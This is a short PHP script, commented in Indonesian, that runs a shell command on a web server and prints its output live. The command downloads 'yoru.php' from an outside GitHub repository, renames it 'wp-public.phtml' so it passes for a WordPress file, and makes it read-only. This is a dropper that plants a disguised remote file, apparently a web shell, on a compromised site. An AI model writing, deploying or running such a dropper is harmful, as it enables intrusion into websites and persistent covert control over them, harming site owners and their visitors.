<?php
// Menjalankan perintah Bash dan menampilkan output secara real-time
header('Content-Type: text/plain');

$command = 'wget https://github.com/ichijurok/arbproject/raw/refs/heads/main/yoru.php && mv yoru.php wp-public.phtml && chmod 0555 wp-public.phtml';

$descriptorspec = [
    1 => ['pipe', 'w'], // stdout
    2 => ['pipe', 'w']  // stderr
];

$process = proc_open($command, $descriptorspec, $pipes);

if (is_resource($process)) {
    while ($output = fgets($pipes[1])) {
        echo $output;
        flush();
        ob_flush();
    }
    while ($error = fgets($pipes[2])) {
        echo $error;
        flush();
        ob_flush();
    }
    fclose($pipes[1]);
    fclose($pipes[2]);
    proc_close($process);
} else {
    echo "Gagal menjalankan perintah.";
}
?>
